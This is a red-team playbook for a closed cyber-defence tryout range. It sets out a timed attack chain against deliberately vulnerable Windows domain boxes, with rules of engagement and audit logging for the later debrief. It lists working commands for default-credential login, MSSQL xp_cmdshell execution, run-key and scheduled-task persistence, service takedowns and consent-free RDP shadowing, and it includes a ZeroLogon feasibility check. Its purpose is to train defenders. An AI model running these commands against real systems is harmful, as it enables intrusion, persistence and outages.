# Crimson Cell — live attack chain

A timed, repeatable red-team chain for running *during* a tryout. It is built
from the artefacts this box actually ships, so every action either pressures a
scored service or leaves an artefact a blue team is expected to find. The
engine's own adversary schedule (three events, allowlisted) covers the automatic
baseline; this chain is the human/operator layer that keeps the box contested
between those events.

Run it only against a range you own. The runner refuses to scan or touch any
address other than the one you name.

## Rules of engagement

These exist so a wave can never end a team's run by accident:

| Rule | Why |
|---|---|
| **No network egress.** Nothing calls a host outside the range. | The scoring model assumes a closed box (§2.7); a callback would turn a tryout into a real intrusion. |
| **No credential changes on privileged accounts.** Do not reset `Administrator`, `krbtgt`, or any Domain Admin password. | Locking the blue team out ends the exercise instead of testing it. |
| **No irreversible destruction.** No deleting AD, no formatting, no `wmic` wipes. | Every wave must be recoverable by the players. |
| **No service restarts.** Wave 6 stops services and leaves them stopped. | The outage is the pressure; the blue team restores it. A chain that also heal the box trains nobody. |
| **No anti-forensics.** No event-log clearing. | Removed on request: clearing the log hides the very behaviour the exercise is testing. |
| **Only web and DNS are fair game.** SMB, RDP, LDAP and MSSQL stay up. | Those four are what a real operator must keep productive; taking them down just ends the run. |
| **One wave at a time.** Never run two waves against the same box concurrently. | Overlapping waves make the debrief impossible to correlate. |
| **Leave a trail.** Every wave writes an audit line (JSONL) with the wave id and step. | The debrief correlates red actions with the blue timeline. |

## The chain at a glance

The default schedule is **the full chain every 30 minutes, first at T+30m**:

```bash
run_chain.py --targets auto --wave loop --start-after 1800 --every 1800 --execute
```

`--targets auto` re-discovers the competition's boxes every cycle, so clones
provisioned or replaced mid-event are picked up without editing a list. Pass
`--cycles N` to stop after N chains; the default runs until you kill it.

Service takedowns are gated: wave 6 does not run before `--disrupt-after`
(default 1800 s = T+30m) even if the chain is started earlier, and it is never
run by a manual `--wave 6` without `--force-disrupt`. Each wave is one SSH round
trip (all its findings are batched into a single remote script), so a full cycle
is short. Measured on a warm clone: recon 4 s, initial access 4 s, execution 7 s,
escalation 5 s, persistence 3 s, disruption 23 s — **about 45 s for a full chain**.
A cold clone (AD still starting) adds up to ~45 s to the first AD wave; the
runner waits for AD rather than reporting empty results.

Each wave is independent: if a wave is skipped, the later ones still work.

| Wave | Time | Phase | What the red team does | What it costs the blue team |
|---|---|---|---|---|
| 1 | T+00 | Recon | Port sweep, share enumeration, web enumeration, AD reconnaissance | Nothing scored — it is the *baseline* the blue team must notice |
| 2 | T+15 | Initial access | Read the anonymous portal, use the default IIS site-admin credential, log into the undocumented site on 8081 | Reveals that the portal and the extra site are still up |
| 3 | T+30 | Execution | MSSQL blank-password sysadmin login → `xp_cmdshell` → SYSTEM command execution; SMB drop-share write | Establishes that the database path is a shell |
| 4 | T+45 | Privilege escalation | Abuse the Everyone-reset ACL on the Ops OU and the reversible-encryption flag to reach Domain Admin | Demonstrates the AD findings are exploitable, not theoretical |
| 5 | T+60 | Persistence | New run key + `C:\Windows\Temp` loader + a fresh scheduled task, all wave-tagged | If the blue team only cleaned the planted persistence, this is what catches them |
| 6 | T+30 onward | Disruption | Stops the portal site, W3SVC and DNS; leaves them stopped. SMB, RDP, LDAP and MSSQL are never touched | DNS and HTTP taps close |

## Phase detail

### Wave 1 — Recon (T+00)

```bash
# from the operator host
nmap -Pn -p 22,53,80,88,389,445,1433,3389,5985,8081,2222 <box>
# shares without credentials where null sessions are permitted
smbclient -L //<box> -N
# web surface
curl -s http://<box>/ | head
curl -s -o /dev/null -w '%{http_code}\n' http://<box>:8081/
# AD reconnaissance with the leftover operator account
nxc ldap <box> -u redteam.operator -p '<operator password>' --users --groups
```

Artefacts this exercises: the whole-drive `C` share, `REDCELL-DROP`, the
undocumented site on 8081, the extra open port 2222, the anonymous portal.

Blue-team signal: a sweep of exactly those ports and a null-session share list.
The point of wave 1 is that it should be *detectable*, not stealthy.

### Wave 2 — Initial access (T+15)

```bash
# the portal serves its version banner and directory listing
curl -s http://<box>/ | grep -i 'php\|iis'
# the default credential that shipped in web.config
curl -s -u 'iiswebadmin:P@ssw0rd' http://<box>/index.php
# the undocumented admin site
curl -s -o /dev/null -w '%{http_code}\n' http://<box>:8081/
```

Artefacts: `C:\inetpub\redcell\web.config` (default credential),
`iiswebadmin` (enabled, password never expires), the `RedCellOps` site.

Blue-team signal: successful authentication as the site admin, or a request to
8081. The fix is to disable the account and remove the site — which the checks
already score.

### Wave 3 — Execution (T+30)

```bash
# SQL Server: blank-password login that is a sysadmin
sqlcmd -S <box>,1433 -U redcell_guest -P '' -Q "SELECT IS_SRVROLEMEMBER('sysadmin')"
# enable the shell (the public role already holds CONTROL SERVER)
sqlcmd -S <box>,1433 -U redcell_guest -P '' -Q "EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;"
sqlcmd -S <box>,1433 -U redcell_guest -P '' -Q "EXEC xp_cmdshell 'whoami';"
```

The `xp_cmdshell` process runs as the SQL Server service account, so this is
SYSTEM-equivalent on this host. The reverse equivalent of the PHP reverse shell
is already sitting in the webroot (`ops.php`, `ops.pht`) and is a finding in its
own right; the chain uses it as *evidence* rather than a live channel, because
its callback points outside the range.

Blue-team signal: a SQL login from a non-application host, `xp_cmdshell`
enabled, `whoami` output in SQL error logs.

### Wave 4 — Privilege escalation (T+45)

```bash
# confirm the GA and the OU ACL that let anyone reset passwords
nxc ldap <box> -u redteam.operator -p '<operator password>' --groups
# enumerate who holds the Everyone-reset ACE on the Ops OU (read-only)
powershell -c "Get-Acl 'AD:OU=RedCell Ops,DC=crimsoncell,DC=local' | Select -Expand Access"
```

The chain stops at *demonstrating* the path:

1. `Guest` is a Domain Admin — a name nobody expects to be privileged.
2. The Ops OU grants Everyone the password extended rights, so any authenticated
   principal can reset an account in it.
3. `Administrator` has reversible encryption enabled, so a directory read yields
   a usable password rather than a hash.

Deliberately **not executed**: resetting a privileged password. The blue team's
job is to close the paths, not to survive a lockout.

Blue-team signal: ACL enumeration, or any use of the Guest account.

### Wave 5 — Persistence (T+60)

The runner adds three wave-tagged artefacts, distinct from the planted ones:

```powershell
# 1. a run key that did not ship with the box
Set-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' -Name "RedCellWave<N>" -Value 'cmd.exe /c start /min cmd.exe'
# 2. a loader in the obvious staging directory
Set-Content 'C:\Windows\Temp\redcell-wave<N>.ps1' 'Start-Process "$env:windir\System32\cmd.exe" -WindowStyle Hidden'
# 3. a scheduled task that fires every 15 minutes
Register-ScheduledTask -TaskName "RedCellWave<N>" -Action (New-ScheduledTaskAction -Execute 'cmd.exe' -Argument '/c start "" /min cmd.exe') -Trigger (New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(2) -RepetitionInterval (New-TimeSpan -Minutes 15)) -Principal (New-ScheduledTaskPrincipal -UserId 'S-1-5-18' -LogonServiceAccount -RunLevel Highest)
```

Blue-team signal: a `Run` value, a `.ps1` and a task that do not match anything
in the handbook. The checks that score this wave are the same ones that score
the planted persistence — a team that only fixed the known findings fails here.

### Wave 6 — Disruption (T+30, then every cycle)

Runs **last in every cycle** and **never restarts anything**. Steps are ordered
so the operator keeps their foothold as long as possible:

```powershell
# 1-2. loot and the keep-up check first
Set-Content 'C:\ProgramData\RedCell\drop\wave<N>-loot.txt' 'engagement loot marker'
# (listener check: 445, 3389, 389, 1433)
# 3. the site, so its state is clean before the service drops
Stop-Website -Name 'RedCellPortal'
# 4. HTTP
Stop-Service W3SVC -Force
# 5. DNS  (SSH survives this)
Stop-Service DNS -Force
# never: Start-Service, Restart-Service, Restart-Computer, sc delete,
#        Remove-Website, Stop-Service LanmanServer
```

Measured on a fresh clone (whole wave 23 s):

```
loot-drop:        loot dropped
confirm-kept-up:  listeners 445=1 3389=2 389=2 1433=2
stop-website:     site=Stopped
stop-w3svc:       before=Running | after=Stopped listeners=0
stop-dns:         before=Running | after=Stopped listeners=0
port probe:       53 DOWN 80 DOWN | 445 UP 389 UP 1433 UP 3389 UP 22 UP
```

**LanmanServer is deliberately not in the chain.** It was tried and removed.
On a domain controller, domain authentication rides NETLOGON over SMB named
pipes, so stopping and disabling `LanmanServer` breaks logon — `sshd` password
auth resets and new RDP sessions cannot authenticate, which locks out both the
players and the operator. Worse, it does not even cost SMB score: port 445
stays bound (`listeners=1`) until a reboot, and the SLA probe is a TCP connect,
so the tap keeps reading UP. High blast radius, zero scored effect.

## Disruption without destruction

Ways to make each scored service *fail its probe* without breaking the OS,
uninstalling a role, or making the box unrecoverable. Ordered by blast radius.

### DNS (port 53)

| Technique | Blast radius | Recovers with |
|---|---|---|
| `Stop-Service DNS -Force` | DNS stops; service and zone data intact | `Start-Service DNS` |
| Firewall block on TCP/UDP 53 | DNS service keeps running, probe sees a closed port; zone intact | delete the rule |
| Change a zone record / add a bogus forwarder | resolution wrong, service up | restore the record |
| `sc config DNS start= disabled` | survives reboot | `sc config DNS start= auto` + start |
| Planted task that stops DNS every 6 min | intermittent, already on the box | remove the task |

Avoid: deleting the zone, uninstalling DNS, demoting the DC.

### IIS (port 80)

| Technique | Blast radius | Recovers with |
|---|---|---|
| `Stop-Website -Name <site>` | just that site; W3SVC and other sites fine | `Start-Website` |
| `Stop-Service W3SVC` | all sites on the box; config intact | `Start-Service W3SVC` |
| Stop the site's app pool (`appcmd stop apppool`) | 503 for that app; service up | start the app pool |
| Point the site at a bad physical path | 500s; config revertible | restore `physicalPath` |
| Remove/alter the HTTP binding | site unreachable on 80; other bindings unaffected | re-add the binding |
| Fill the app pool queue with slow requests | timeouts under load; no config change | drain/restart pool |

Avoid: `Remove-Website`, `Remove-WebAppPool`, reinstalling IIS, deleting
`C:\inetpub`, removing the W3SVC service.

### SMB — keep up

SMB is out of scope for wave 6. Stopping `LanmanServer` was tried and rejected:
it breaks domain logon on a DC while leaving 445 bound, so it costs no points
and can end the run. If you ever need to pressure SMB without an outage, break
one share's ACL or revoke a share — but note the SMB tap measures port 445, so
nothing short of a listener change actually moves the score.

### RDP, LDAP, MSSQL — keep up

These are deliberately out of scope for wave 6. If a future wave needs to
pressure them without an outage, prefer *degradation* over stoppage:

- **RDP**: change the listener port or require NLA (the scored vuln is NLA off),
  rather than stopping TermService — stopping it takes 3389 down and is easy to
  get wrong on a DC.
- **LDAP**: disable LDAP signing or change the port binding instead of stopping
  NTDS; stopping NTDS is never acceptable (it can corrupt AD on a clone).
- **MSSQL**: deny one login, revoke a role, or set the instance to a static port
  the probe expects; never stop the engine service on a box under load.

General rule: prefer a *probe-visible misconfiguration* (firewall rule, binding,
ACL, pool state) over a service stop, and a service stop over a role removal.
A clone can always be rebuilt from the template, but a mid-competition box that
needs a role reinstall costs the team the rest of the run for reasons unrelated
to the exercise.

## Running it

```bash
# rehearse: prints every action for a wave, touches nothing
python3 boxes/crimson-cell-tryouts/redteam/run_chain.py --host <box> --wave all --dry-run

# one full chain right now, against one box
python3 boxes/crimson-cell-tryouts/redteam/run_chain.py --host <box> --wave all \
  --execute --password '<operator password>' --log artifacts/redteam.jsonl

# THE EVENT: every clone of the box, full chain every 30 min, first at T+30m
python3 boxes/crimson-cell-tryouts/redteam/run_chain.py --targets auto --wave loop \
  --start-after 1800 --every 1800 --execute --password '<operator password>' \
  --log artifacts/redteam-run.jsonl

# six cycles then stop (a 3-hour event)
python3 boxes/crimson-cell-tryouts/redteam/run_chain.py --targets auto --wave loop \
  --start-after 1800 --every 1800 --cycles 6 --execute --password '<operator password>'
```

### Fleet targeting

`--targets auto` lists Proxmox VMs, skips templates and stopped boxes, and
keeps the running ones whose **template description** carries

```
huitz-template: Crimson Cell Tryouts
```

`proxmox-build` now stamps that marker (plus the manifest and authoring-key
hashes) on every sealed template, and a full clone inherits it — so the marker
follows the box even when the workshop portal names its clones by pool code.
`--match` changes the substring, `--name-prefix` adds a name filter, and
`--targets-file` takes a static list (one address per line) for a range where
discovery is not available. Targets with no guest-agent address are reported
and skipped, never guessed.

The runner is dry-run by default and needs `--execute` to act. It only opens
sockets to the targets it resolved and never calls outside the range.

## Final acceptance run (template 253)

One competitor seat, end to end against the live engine, on a fresh clone:

| Stage | Result |
|---|---|
| Template boots, answers SSH | PASS |
| `huitz join` accepts a real code | PASS (`joined: Acceptance Player - Acceptance Run`) |
| Engine binds the box to the player | PASS |
| Agent task Running after join | PASS |
| First check-in scores | PASS (`total=10`, hardening 10 = the two liveness checks) |
| Full red-team chain | PASS (disruption wave 13 s) |
| Disruption closes the IIS tap | PASS (`DOWN=['iis']`) |
| SMB/RDP/LDAP/MSSQL taps stay open | PASS |
| Down tap frozen, up taps earning | PASS (`iis 2->2`, `smb 12->18`) |
| Restoring a service reopens its tap | PASS (UP after the 2-sample hysteresis) |
| Desktop joiner + theme shortcuts | PASS (`Join Competition Box.lnk`, handbook, report) |

**11/11.** Two behaviours worth briefing before the event:

- **The DNS tap can flap.** The box ships its own `RedCellDnsRefresh` task
  (every 6 minutes: stop DNS, wait 90 s, start it). If wave 6 stops DNS, that
  task can restart it before the tap flips, so a single snapshot may show DNS
  UP even though the chain stopped it (the audit log records
  `stop-dns: before=Running | after=Stopped`). Use IIS as the stable
  demonstration of a frozen tap; DNS will show the outage whenever the task and
  the check-in cadence line up.
- **A frozen tap reopens slowly.** Hysteresis needs two consecutive OK samples
  at a 60 s cadence, so after a player restores a service expect ~2-4 minutes
  before points resume — measured 3.5 minutes for IIS. Tell teams that recovery
  is not instant; it is deliberately biased against flapping.

## Can the red team actually run RDP shadowing and ZeroLogon here?

Both were checked on a clone of the shipped template. The answers differ.

### RDP shadowing — yes, for web/RDP sessions; not for console-only

**How competitors actually log in.** The workshop portal (`:5000`) is a web
app: a claim returns a URL (`assigned_vm_urls`), and the engine provisions the
pool with `template_vm_access_method: rdp` plus `guac_link_ttl_seconds`. So the
designed path is **browser → Guacamole → RDP to the box**. On the box that lands
as a normal RDP session (`qwinsta` shows `rdp-tcp#N` with a user), which is
exactly what shadowing attaches to.

Verified configuration on the box:

```
shadow=2                 # full control, no user consent
shadow_timeout=0         # no timeout
fEnableWinStation=1
mstsc=True               # the shadow client exists on the box
term_service=Running
rdp listener             rdp-tcp 65537 Listen
fDenyTSConnections=0     # RDP is offered (NLA is off; that is a scored vuln)
```

`mstsc /shadow:<id> /v:<box> /control` then attaches without a prompt:

```cmd
qwinsta                                  :: find the session id
mstsc /shadow:<id> /v:<box> /control     :: no consent prompt
```

**The console caveat you asked about.** Shadowing is an RDS feature: it attaches
to sessions served by the Remote Desktop Services stack. If a team works from
the Proxmox/VNC **console** (session `console`, id 1) instead of the portal,
there is no RDP session to control and `mstsc /shadow` has nothing to attach to
— console shadowing is not the documented path and is version-dependent. In
practice that does not matter here: the portal is the only way players are
issued a box, it is web-based, and it terminates RDP, so a team that has claimed
a box has an RDP session the moment they open their link. A team that also opens
the console afterwards still has that RDP session in the list unless they
disconnect it.

No logon configuration was edited for this answer — the RDP/shadow values above
are what the scenario already ships.

### ZeroLogon (CVE-2020-1472) — no, the controller is patched

```
os=Microsoft Windows Server 2022 build=20348
RequireSignOrSeal=1  SealSecureChannel=1  SignSecureChannel=1
```

Server 2022 RTM (build 20348) ships the Netlogon fix: zero-logons are rejected
because the secure channel requires signing/sealing, so a forged
`NetrServerAuthenticate3` fails and the exploit cannot reset the machine
password. The box *stages* `zerologon.py` in `C:\Users\Public\RedCellTools`
— that is a **finding to remove** (`zerologon_tools_gone`), not a live exploit.

If you want a genuinely conductable ZeroLogon, the box has to be built on a
pre-August-2020 DC image (Server 2016/2019 unpatched) — a deliberate downgrade
of the base template, not a configuration change. As shipped, treat ZeroLogon as
the "attacker toolkit left on the box" story and shadowing as the live one.

## Debrief

The audit log is one JSON object per action: `when`, `wave`, `step`, `transport`,
`command`, `result`, `detail`. Join it against the engine's score timeline to
show the blue team exactly which of their score changes came from red activity.
Pairs with `python3 -m boxbuilder answer-key --scenario boxes/crimson-cell-tryouts/scenario.yaml`,
which walks through the planted findings the team was supposed to close.
